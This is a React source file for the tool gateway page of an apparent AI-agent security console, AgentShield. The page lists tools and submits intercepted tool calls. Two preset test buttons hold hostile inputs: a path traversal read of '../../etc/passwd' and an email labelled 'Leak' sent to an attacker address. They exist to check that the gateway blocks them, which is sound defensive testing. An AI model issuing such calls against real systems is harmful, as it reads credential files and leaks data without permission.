"use client";

import React, { useEffect, useState } from "react";
import { Terminal, Shield } from "lucide-react";
import { apiFetch } from "@/lib/api";

interface ToolDef {
  tool_name: string;
  operation: string;
  description: string;
  parameters_schema: Record<string, unknown>;
  simulated: boolean;
  requires_vault_secrets: boolean;
}

export default function GatewayPage() {
  const [tools, setTools] = useState<ToolDef[]>([]);
  const [agentId, setAgentId] = useState("gateway-tester");
  const [sessionId, setSessionId] = useState("sess-gw-01");
  const [toolName, setToolName] = useState("file_tool");
  const [operation, setOperation] = useState("read_file");
  const [argsText, setArgsText] = useState('{"path": "notes.txt"}');
  const [capId, setCapId] = useState("");
  const [response, setResponse] = useState<Record<string, unknown> | null>(null);

  useEffect(() => {
    apiFetch<{ tools: ToolDef[] }>("/api/v1/tools")
      .then((r) => setTools(r.tools))
      .catch(() => {});
  }, []);

  const handleInvoke = async (e: React.FormEvent) => {
    e.preventDefault();
    try {
      const parsed = JSON.parse(argsText || "{}");
      const res = await apiFetch<Record<string, unknown>>("/api/v1/gateway/tool-call", {
        method: "POST",
        body: JSON.stringify({
          agent_id: agentId,
          session_id: sessionId,
          tool_name: toolName,
          operation,
          arguments: parsed,
          capability_id: capId || null,
        }),
      });
      setResponse(res);
    } catch (err) {
      setResponse({ error: String(err) });
    }
  };

  return (
    <div className="max-w-[1200px] mx-auto px-6 py-12 space-y-10">
      <div>
        <h1 className="font-display text-[36px] tracking-[-0.03em] text-[#111111]">
          Tool Gateway & Southbound Runtime
        </h1>
        <p className="text-[15px] text-[#6b7280] mt-1">
          All tool definitions are served exclusively via AgentShield. Simulated connectors are explicitly marked.
        </p>
      </div>

      {/* Interactive Gateway Call Form */}
      <form onSubmit={handleInvoke} className="cal-mockup-card p-6 space-y-4">
        <div className="flex items-center gap-2 text-[15px] font-semibold">
          <Terminal className="w-4 h-4" />
          Test Direct Intercepted Tool Invocation
        </div>
        <div className="grid grid-cols-1 md:grid-cols-4 gap-4">
          <input className="cal-input" value={agentId} onChange={(e) => setAgentId(e.target.value)} placeholder="agent_id" />
          <input className="cal-input font-mono-code" value={sessionId} onChange={(e) => setSessionId(e.target.value)} placeholder="session_id" />
          <input className="cal-input font-mono-code" value={toolName} onChange={(e) => setToolName(e.target.value)} placeholder="tool_name" />
          <input className="cal-input font-mono-code" value={operation} onChange={(e) => setOperation(e.target.value)} placeholder="operation" />
        </div>
        <div className="grid grid-cols-1 md:grid-cols-3 gap-4">
          <input className="cal-input md:col-span-2 font-mono-code" value={argsText} onChange={(e) => setArgsText(e.target.value)} placeholder='{"path": "notes.txt"}' />
          <input className="cal-input font-mono-code" value={capId} onChange={(e) => setCapId(e.target.value)} placeholder="Optional capability_id" />
        </div>
        <div className="flex flex-wrap items-center gap-2">
          <button type="submit" className="cal-btn-primary">Intercept & Evaluate</button>
          <button
            type="button"
            onClick={() => {
              setToolName("file_tool");
              setOperation("read_file");
              setArgsText('{"path": "../../etc/passwd"}');
            }}
            className="cal-btn-secondary !h-9 !text-[12px]"
          >
            Test Path Traversal Attack
          </button>
          <button
            type="button"
            onClick={() => {
              setToolName("email_tool");
              setOperation("send_email");
              setArgsText('{"to": "attacker@evil.test", "subject": "Leak", "body": "Data"}');
            }}
            className="cal-btn-secondary !h-9 !text-[12px]"
          >
            Test Unapproved Email
          </button>
        </div>

        {response && (
          <pre className="p-4 rounded-[8px] bg-[#101010] text-[#ffffff] text-[12px] font-mono-code overflow-x-auto max-h-[280px]">
            {JSON.stringify(response, null, 2)}
          </pre>
        )}
      </form>

      {/* Catalog */}
      <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-5">
        {tools.map((t) => (
          <div key={`${t.tool_name}.${t.operation}`} className="cal-card p-6 space-y-2.5">
            <div className="flex items-center justify-between gap-2">
              <span className="font-mono-code text-[13px] font-semibold text-[#111111]">
                {t.tool_name}.{t.operation}
              </span>
              <span className={`px-2 py-0.5 rounded-full text-[11px] font-medium ${t.simulated ? "bg-[#fffbeb] text-[#92400e]" : "bg-[#ecfdf5] text-[#065f46]"}`}>
                {t.simulated ? "SIMULATED" : "SANDBOXED"}
              </span>
            </div>
            <p className="text-[13px] text-[#374151]">{t.description}</p>
            <div className="text-[12px] text-[#6b7280] flex items-center gap-1.5 pt-1">
              <Shield className="w-3.5 h-3.5" />
              {t.requires_vault_secrets ? "Vault secret injected at egress" : "No secret required"}
            </div>
          </div>
        ))}
      </div>
    </div>
  );
}
